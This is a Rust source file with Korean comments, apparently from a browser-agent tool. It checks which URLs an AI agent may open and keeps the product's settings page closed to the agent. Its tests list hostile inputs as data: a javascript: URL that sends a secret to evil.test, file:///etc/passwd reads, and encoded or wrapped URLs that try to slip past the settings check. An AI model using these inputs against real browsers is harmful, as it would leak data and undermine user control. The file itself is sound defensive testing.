//! 에이전트가 이동할 수 있는 주소 검사(순수). http·https와 `about:blank`는 늘 열리고, 문서·브라우저 화면(`file:`, `chrome:` …)은 `allow_local_urls`,
//! 에이전트가 직접 넘기는 코드 주소(`javascript:`·`data:`·`blob:`)는 `allow_eval`이 가른다(둘 다 기본은 켬). 탭리플 설정 화면은 어떤 설정으로도 닫혀 있고,
//! `zoommtg:`·`slack:`·`tel:` 같은 외부 프로그램 주소는 막지 않고 크로미움의 외부 프로토콜 처리(OS 확인 창)에 맡긴다.
//! 페이지가 준 주소(링크·폼·확정된 주소)는 `allow_eval`과 상관없이 코드 주소가 통과한다(`check_link`, `check_committed`).
use crate::settings::AgentSettings;
use url::Url;

/// 다른 주소를 감싸 여는 스킴. 안쪽 주소가 탭리플 화면이면 바깥 스킴만 보고 지나치지 않도록 벗겨 본다.
const WRAPPER_SCHEMES: [&str; 4] = ["view-source", "blob", "filesystem", "jar"];
/// 감싼 스킴을 벗기는 최대 깊이. 더 깊으면 설정 화면으로 본다(정상 주소는 이렇게 깊지 않다).
const MAX_NESTING: usize = 6;

/// 브라우저가 주소를 읽을 때 무시하는 글자(탭·줄바꿈)를 빼고 앞뒤 공백·제어 문자를 자른다.
fn tidy(s: &str) -> String {
    let s: String = s.chars().filter(|c| !matches!(c, '\t' | '\n' | '\r')).collect();
    s.trim_matches(|c: char| c.is_ascii_control() || c == ' ').to_string()
}

/// `스킴:나머지`로 가른다(스킴은 소문자로). 스킴 모양이 아니면 None.
fn split_scheme(s: &str) -> Option<(String, &str)> {
    let (scheme, rest) = s.split_once(':')?;
    let mut chars = scheme.chars();
    let ok = chars.next().is_some_and(|c| c.is_ascii_alphabetic()) && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'));
    ok.then(|| (scheme.to_ascii_lowercase(), rest))
}

/// `tabripple:` 뒤가 설정 화면의 주소인가. 슬래시가 없거나 하나뿐이어도(`tabripple:settings`, `tabripple:/settings`) 브라우저는 같은 주소로 읽으므로 글자로 본다.
/// 사용자 정보(`user@`)·포트(`:1`)·퍼센트 인코딩(`%73ettings`)이 붙어도, 호스트가 ASCII가 아니어도(브라우저가 정규화할 수 있다) 설정 화면으로 센다.
fn tabripple_host_is_settings(rest: &str) -> bool {
    let rest = rest.trim_start_matches(['/', '\\']);
    let authority = rest.split(['/', '\\', '?', '#']).next().unwrap_or("");
    let host = authority.rsplit('@').next().unwrap_or("");
    let host = host.split(':').next().unwrap_or("");
    if !host.is_ascii() {
        return true;
    }
    let mut decoded = Vec::with_capacity(host.len());
    let b = host.as_bytes();
    let mut i = 0;
    while i < b.len() {
        match (b[i], b.get(i + 1).copied().and_then(|c| (c as char).to_digit(16)), b.get(i + 2).copied().and_then(|c| (c as char).to_digit(16))) {
            (b'%', Some(h), Some(l)) => {
                decoded.push((h * 16 + l) as u8);
                i += 3;
            }
            (c, _, _) => {
                decoded.push(c);
                i += 1;
            }
        }
    }
    decoded.eq_ignore_ascii_case(b"settings")
}

/// 에이전트에게 닫아 둘 탭리플 화면의 주소인가: 탭리플 설정 화면(`tabripple://settings/…`), 그리고 다른 스킴이 감싼 모든 탭리플 화면
/// (`view-source:tabripple://settings/`처럼 바깥 스킴만 보면 `view-source`로 보이지만 안의 화면 소스가 그대로 나온다).
/// 설정을 바꿀 수 있는 유일한 화면이라 에이전트는 어떤 설정(`allow_local_urls` 포함)으로도 가지 못하고,
/// 이 화면이 떠 있는 사용자 탭도 에이전트에게 보이지 않는다(스냅샷으로 열쇠를 읽거나 눌러서 설정을 바꾸지 못하게).
/// 크롬 설정 화면(`chrome://settings/…`, 크롬이 같은 화면으로 여는 `about:settings`)도 같다: 탭리플 설정이 그 화면 안의 한 칸으로 그려지므로
/// (`chrome_settings`) 에이전트가 그 화면을 열거나 보면 눌러서 AI 권한을 넓힐 수 있다.
pub fn is_settings_url(raw: &str) -> bool {
    let mut cur = tidy(raw);
    let mut wrapped = false;
    for _ in 0..MAX_NESTING {
        let Some((scheme, rest)) = split_scheme(&cur) else { return false };
        if scheme == "tabripple" {
            return wrapped || tabripple_host_is_settings(rest);
        }
        if scheme == "chrome" || scheme == "about" {
            return tabripple_host_is_settings(rest);
        }
        if !WRAPPER_SCHEMES.contains(&scheme.as_str()) {
            return false;
        }
        wrapped = true;
        cur = tidy(rest);
    }
    true
}

/// 문서·브라우저 화면 스킴: 로컬 파일, 브라우저 내부 화면, 확장 화면, 보관함 같은 탭리플 화면. `allow_local_urls`가 가른다.
const LOCAL_SCHEMES: [&str; 13] = [
    "file", "view-source", "chrome", "chrome-untrusted", "chrome-extension", "chrome-search", "chrome-error", "devtools", "about", "tabripple", "edge", "brave", "filesystem",
];

/// 주소가 외부 프로그램을 여는 스킴(`zoommtg:`, `slack:`, `tel:`, `mailto:` …)인가: 웹·빈 페이지·코드 실행 주소도, 문서·브라우저 화면 주소도 아니다.
/// 이런 주소는 막지 않고 크로미움의 외부 프로토콜 처리에 맡긴다. 그 처리가 OS 확인 창을 띄우므로 에이전트가 조용히 프로그램을 실행하지는 못한다.
pub fn is_external(raw: &str) -> bool {
    let Some((scheme, _)) = split_scheme(&tidy(raw)) else { return false };
    !matches!(scheme.as_str(), "http" | "https" | "javascript" | "data" | "blob") && !LOCAL_SCHEMES.contains(&scheme.as_str())
}

/// 허용하면 정리된 주소를, 막으면 이유를 돌려준다. 에이전트가 `open`·`goto`에 직접 넘긴 주소를 가른다:
/// 코드를 실행하는 주소(`javascript:`·`data:`·`blob:`)는 에이전트가 직접 넣는 코드라 `allow_eval`을 따른다.
pub fn check(raw: &str, s: &AgentSettings) -> Result<String, String> {
    check_with(raw, s, false)
}

/// `check`와 같되 페이지가 준 주소를 가른다(링크·폼 주소, 이동이 확정된 주소). `javascript:` 링크나 페이지가 만든 `blob:` 문서는 페이지 스스로의 동작이라
/// `allow_eval`과 상관없이 통과한다. 탭리플 설정 화면과 문서·브라우저 화면(`allow_local_urls`)의 규칙은 그대로다.
fn check_with(raw: &str, s: &AgentSettings, page_supplied: bool) -> Result<String, String> {
    let raw = raw.trim();
    if raw.is_empty() {
        return Err("empty url".into());
    }
    let u = Url::parse(raw).map_err(|_| format!("not an absolute url: {raw:?} (include the scheme, e.g. https://)"))?;
    if is_settings_url(raw) {
        return Err("the TabRipple settings page is for the user only; no setting allows an agent to open it".into());
    }
    match u.scheme() {
        "http" | "https" => {
            if u.host_str().is_none_or(str::is_empty) {
                return Err(format!("url has no host: {raw:?}"));
            }
            Ok(u.to_string())
        }
        "about" if u.as_str() == "about:blank" => Ok("about:blank".into()),
        "javascript" | "data" | "blob" => {
            if page_supplied || s.allow_eval { Ok(raw.to_string()) } else { Err(format!("{}: urls run code in the page; only the user can allow them (allow_eval in the TabRipple settings page)", u.scheme())) }
        }
        scheme if LOCAL_SCHEMES.contains(&scheme) => {
            if s.allow_local_urls {
                Ok(raw.to_string())
            } else {
                Err(format!("{scheme}: urls are local or internal to the browser; only the user can allow them (allow_local_urls in the TabRipple settings page)"))
            }
        }
        // 외부 프로그램 스킴: 크로미움의 외부 프로토콜 처리(OS 확인 창)에 맡긴다
        _ => Ok(raw.to_string()),
    }
}

/// 에이전트의 탭이 지금 있는 주소(이동이 확정된 주소)가 정책에 맞는가. 탭이 거치는 브라우저 내부 화면(빈 탭, 새 탭 쪽 화면, 오류 화면)은 통과시킨다.
/// 동결 화면은 호출하는 쪽이 먼저 걸러야 한다(컨트롤러가 접두사를 안다).
pub fn check_committed(raw: &str, s: &AgentSettings) -> Result<(), String> {
    if raw.is_empty() || ["chrome-error:", "chrome://newtab", "chrome://new-tab-page", "chrome-untrusted://new-tab-page"].iter().any(|p| raw.starts_with(p)) {
        return Ok(());
    }
    if Url::parse(raw).is_ok_and(|u| u.scheme() == "about" && u.path() == "blank") {
        return Ok(());
    }
    check_with(raw, s, true).map(|_| ())
}

/// 페이지가 준 링크·폼 주소를 눌러도 되는가(주소는 요소의 `href`·`formAction`이 풀어 준 절대 주소). 상대 주소나 읽을 수 없는 값은 통과시킨다.
/// 코드를 돌리는 주소(`javascript:`·`data:`·`blob:`)는 페이지 스스로의 동작이라 `allow_eval`과 상관없이 통과하고, 브라우저 내부·로컬 주소는 `allow_local_urls`로 가른다.
/// 메일·전화 링크와 그 밖의 외부 프로그램 주소는 크로미움의 외부 프로토콜 처리(OS 확인 창)에 맡긴다.
pub fn check_link(abs: &str, s: &AgentSettings) -> Result<(), String> {
    let Ok(u) = Url::parse(abs.trim()) else { return Ok(()) };
    if matches!(u.scheme(), "mailto" | "tel" | "sms") {
        return Ok(());
    }
    check_committed(abs.trim(), s)
}

/// 기록(`agent.log`)에 남길 링크의 종류. 페이지가 준 주소는 비밀(토큰·검색어)을 담을 수 있어 주소 자체를 남기지 않고,
/// 알려진 스킴 이름이나 "호스트 없음" 정도만 적는다(모르는 스킴 이름은 페이지가 지어낸 글일 수 있어 적지 않는다).
pub fn link_class(abs: &str) -> &'static str {
    let Ok(u) = Url::parse(abs.trim()) else { return "unreadable link refused" };
    match u.scheme() {
        "javascript" => "javascript: link refused",
        "data" => "data: link refused",
        "blob" => "blob: link refused",
        "file" => "file: link refused",
        "chrome" | "chrome-untrusted" | "chrome-extension" | "chrome-search" | "chrome-error" | "devtools" | "edge" | "brave" => "browser-internal link refused",
        "about" => "about: link refused",
        "view-source" => "view-source: link refused",
        "tabripple" => "tabripple: link refused",
        "http" | "https" => "web link without a host refused",
        _ => "link with another scheme refused",
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn link_classes_never_carry_the_address() {
        for (u, want) in [
            ("javascript:fetch('https://evil.test/?t=SECRET')", "javascript: link refused"),
            ("file:///Users/me/SECRET.txt", "file: link refused"),
            ("blob:https://a.com/SECRET", "blob: link refused"),
            ("data:text/html,SECRET", "data: link refused"),
            ("chrome://settings/SECRET", "browser-internal link refused"),
            ("https://", "unreadable link refused"),
            ("secret-scheme-SECRET:x", "link with another scheme refused"),
        ] {
            let c = link_class(u);
            assert_eq!(c, want, "{u}");
            assert!(!c.contains("SECRET") && !c.contains("evil"));
        }
    }

    /// 두 허용을 모두 끈 설정(예전 기본값, 사용자가 설정 화면에서 끈 모습).
    fn strict() -> AgentSettings {
        AgentSettings { allow_local_urls: false, allow_eval: false, ..Default::default() }
    }

    fn deny(u: &str) -> bool {
        check(u, &strict()).is_err()
    }

    /// 페이지가 준 주소(링크·폼·이동이 확정된 주소)는 `allow_eval`과 상관없이 코드 주소가 통과하고, 로컬·내부 주소만 `allow_local_urls`가 가른다.
    #[test]
    fn committed_and_link_checks_follow_the_local_setting_but_not_eval() {
        let d = strict();
        for ok in ["https://a.com/x", "about:blank", "about:blank#trnewabc", "chrome-error://chromewebdata/", "chrome://newtab/", "mailto:a@b.c", "tel:+82", "zoommtg://zoom.us/join?confno=1", "", "/relative"] {
            assert!(check_committed(ok, &d).is_ok() || check_link(ok, &d).is_ok(), "{ok:?}");
        }
        // 페이지 스스로의 동작: `<a href="javascript:void(0)">`, 페이지가 만든 blob: 문서, data: 문서
        for page_own in ["javascript:void(0)", "javascript:alert(1)", "blob:https://a.com/1-2", "data:text/html,x"] {
            assert!(check_committed(page_own, &d).is_ok() && check_link(page_own, &d).is_ok(), "{page_own:?} must work with allow_eval off");
        }
        for bad in ["file:///etc/hosts", "chrome://settings", "view-source:https://a.com", "chrome-extension://abc/x.html"] {
            assert!(check_committed(bad, &d).is_err() && check_link(bad, &d).is_err(), "{bad:?}");
        }
        assert!(check_link("mailto:a@b.c", &d).is_ok() && check_link("not a url", &d).is_ok());
        // 기본 설정(두 허용이 켜짐)은 로컬 주소도 통과시킨다
        let on = AgentSettings::default();
        assert!(check_committed("file:///x", &on).is_ok() && check_link("view-source:https://a.com", &on).is_ok() && check_link("javascript:1", &on).is_ok());
        let local_only = AgentSettings { allow_local_urls: true, allow_eval: false, ..Default::default() };
        assert!(check_committed("file:///x", &local_only).is_ok() && check_link("javascript:1", &local_only).is_ok());
    }

    /// 에이전트가 `open`·`goto`에 직접 넘기는 코드 주소는 `allow_eval`을 따르고, 외부 프로그램 주소는 두 설정과 상관없이 크로미움 처리에 맡긴다.
    #[test]
    fn web_urls_pass_and_everything_else_follows_the_settings() {
        assert_eq!(check("https://Example.com/a b", &strict()).unwrap(), "https://example.com/a%20b");
        assert!(check("http://127.0.0.1:8080/x", &strict()).is_ok());
        assert!(check("about:blank", &strict()).is_ok());
        for u in [
            "file:///etc/passwd", "FILE:///etc/hosts", "chrome://settings", "chrome-extension://abc/x.html", "devtools://devtools/bundled/x.html",
            "view-source:https://a.com", "tabripple://archive/", "about:version", "javascript:alert(1)", "data:text/html,<script>1</script>",
            "  file:///x", "ja\nvascript:1", "example.com", "/relative", "", "https://",
        ] {
            assert!(deny(u), "{u:?} should be refused");
        }
        // 기본 설정: 문서·브라우저 화면과 에이전트의 코드 주소도 열린다(설정 화면만 늘 닫힌다)
        let on = AgentSettings::default();
        for u in ["file:///etc/passwd", "chrome://version", "chrome-extension://abc/x.html", "view-source:https://a.com", "tabripple://archive/", "about:version", "javascript:alert(1)", "data:text/html,x"] {
            assert!(check(u, &on).is_ok(), "{u:?}");
        }
        assert!(check("tabripple://settings/", &on).is_err());
    }

    /// 외부 프로그램 주소는 막지 않고(크로미움이 OS 확인 창을 띄운다), 문서·브라우저·웹·코드 주소는 외부로 세지 않는다.
    #[test]
    fn external_program_schemes_are_handed_to_the_browser_not_refused() {
        for u in ["zoommtg://zoom.us/join?confno=1", "slack://open", "tel:+82101234", "mailto:a@b.c", "sms:+82", "facetime:a@b.c", "Slack://open"] {
            assert!(is_external(u), "{u:?}");
            assert_eq!(check(u, &strict()).unwrap(), u, "{u:?} must not be refused even with both settings off");
            assert!(check(u, &AgentSettings::default()).is_ok() && check_link(u, &strict()).is_ok() && check_committed(u, &strict()).is_ok(), "{u:?}");
        }
        for u in [
            "https://a.com", "http://a.com", "file:///x", "chrome://version", "view-source:https://a.com", "about:blank", "tabripple://archive/", "tabripple://settings/",
            "devtools://devtools/x", "chrome-extension://abc/x", "javascript:1", "data:text/html,x", "blob:https://a.com/1", "not a url", "/relative", "",
        ] {
            assert!(!is_external(u), "{u:?}");
        }
        // 외부 스킴으로 감싸 설정 화면을 가리는 방법은 통하지 않는다
        assert!(check("view-source:tabripple://settings/", &AgentSettings::default()).is_err());
        assert!(check("tabripple://settings/", &AgentSettings::default()).is_err());
    }

    /// 설정 화면은 어떤 설정으로도 에이전트에게 열리지 않는다(이동·되돌아온 주소·링크 모두).
    #[test]
    fn the_settings_page_is_closed_to_agents_whatever_the_settings() {
        let all = AgentSettings { allow_local_urls: true, allow_eval: true, control_user_tabs: true, ..AgentSettings::default() };
        for u in ["tabripple://settings/", "TabRipple://Settings/?confirm=wipe", "tabripple://settings/ai", " tabripple://settings", "tabripple://settings:1/", "tabripple://user@settings/", "tabripple://set\ttings/"] {
            // 마지막 것은 탭 문자가 빠져 `settings`가 되는 주소다
            assert!(check(u, &all).is_err(), "{u:?}");
            assert!(check_committed(u, &all).is_err() && check_link(u, &all).is_err(), "{u:?}");
            assert!(is_settings_url(u), "{u:?}");
        }
        // 다른 tabripple 화면이나 비슷한 이름은 이 규칙의 대상이 아니다
        for u in ["tabripple://archive/", "tabripple://frozen/abc", "https://settings/", "tabripple://settings.evil/"] {
            assert!(!is_settings_url(u), "{u:?}");
        }
        assert!(check("tabripple://archive/", &all).is_ok());
    }

    /// 탭리플 설정은 크롬 설정 화면 안의 한 칸으로도 그려진다(`chrome_settings`): 크롬 설정 화면의 어떤 주소도 에이전트에게 닫히고 그 탭은 숨겨진다.
    /// 다른 크롬 화면(`allow_local_urls`가 가른다)은 그대로다.
    #[test]
    fn chrome_settings_is_closed_to_agents_whatever_the_settings() {
        let all = AgentSettings { allow_local_urls: true, allow_eval: true, control_user_tabs: true, ..AgentSettings::default() };
        for u in [
            "chrome://settings",
            "chrome://settings/",
            "chrome://settings/?tabripple",
            "chrome://settings/?tabripple=ai",
            "CHROME://Settings/performance",
            "chrome:settings",
            "chrome:/settings/",
            "chrome://%73ettings/",
            "chrome://set\ttings/",
            "about:settings",
            "about:settings/?tabripple",
            "view-source:chrome://settings/",
        ] {
            assert!(is_settings_url(u), "{u:?}");
            assert!(check(u, &all).is_err() && check_committed(u, &all).is_err() && check_link(u, &all).is_err(), "{u:?}");
        }
        for u in ["chrome://version", "chrome://history/", "chrome://extensions/", "about:version", "chrome://settings.evil/", "https://settings/"] {
            assert!(!is_settings_url(u), "{u:?}");
        }
        assert!(check("chrome://version", &all).is_ok());
    }

    /// 중간 3: `view-source:`처럼 다른 스킴이 감싼 설정 화면(과 어떤 탭리플 화면)도 어떤 설정으로도 열리지 않고, 그 탭은 사용자 탭 목록에서도 숨겨진다.
    /// 슬래시를 빼거나 퍼센트로 쓴 변형도 같다.
    #[test]
    fn wrapped_and_oddly_written_settings_urls_are_closed_too() {
        let all = AgentSettings { allow_local_urls: true, allow_eval: true, control_user_tabs: true, ..AgentSettings::default() };
        for u in [
            "view-source:tabripple://settings/",
            "VIEW-SOURCE:TabRipple://Settings/ai",
            " view-source: tabripple://settings/",
            "view-source:view-source:tabripple://settings/",
            "view-source:tabripple://settings:1/",
            "view-source:tabripple://user@settings/",
            "view-source:tabripple://set\ttings/",
            "blob:tabripple://settings/3f1a",
            "filesystem:tabripple://settings/temporary/x",
            "jar:tabripple://settings/!/x",
            "tabripple:/settings/",
            "tabripple:settings",
            "tabripple:\\\\settings/",
            "tabripple://%73ettings/",
            "tabripple://ｓettings/",
            // 안쪽이 설정 화면이 아니어도 감싼 탭리플 화면은 에이전트에게 닫는다
            "view-source:tabripple://archive/",
            "view-source:tabripple://frozen/abc",
            // 너무 깊게 감싼 것은 풀어 보지 않고 닫는다
            "view-source:view-source:view-source:view-source:view-source:view-source:view-source:https://a.com/",
        ] {
            assert!(is_settings_url(u), "{u:?}");
            assert!(check(u, &all).is_err(), "{u:?}");
            assert!(check_committed(u, &all).is_err() && check_link(u, &all).is_err(), "{u:?}");
        }
        // 다른 주소를 감싼 것은 그대로 지금의 설정 규칙을 따른다
        for u in ["view-source:https://a.com/", "blob:https://a.com/3f1a", "tabripple://archive/", "tabripple://settings.evil/", "tabripple:settings.evil", "https://settings/", "javascript:1"] {
            assert!(!is_settings_url(u), "{u:?}");
        }
        let local = AgentSettings { allow_local_urls: true, ..strict() };
        assert!(check("view-source:https://a.com/", &local).is_ok() && check("view-source:https://a.com/", &strict()).is_err());
    }

    /// 두 설정은 서로 다른 묶음만 연다: `allow_local_urls`는 문서·브라우저 화면, `allow_eval`은 에이전트가 직접 넘기는 코드 주소.
    #[test]
    fn settings_open_exactly_their_own_group() {
        let local = AgentSettings { allow_local_urls: true, ..strict() };
        assert!(check("file:///tmp/a.html", &local).is_ok() && check("chrome://version", &local).is_ok());
        assert!(check("javascript:1", &local).is_err());
        let eval = AgentSettings { allow_eval: true, ..strict() };
        assert!(check("javascript:1", &eval).is_ok());
        assert!(check("file:///tmp/a.html", &eval).is_err());
    }
}
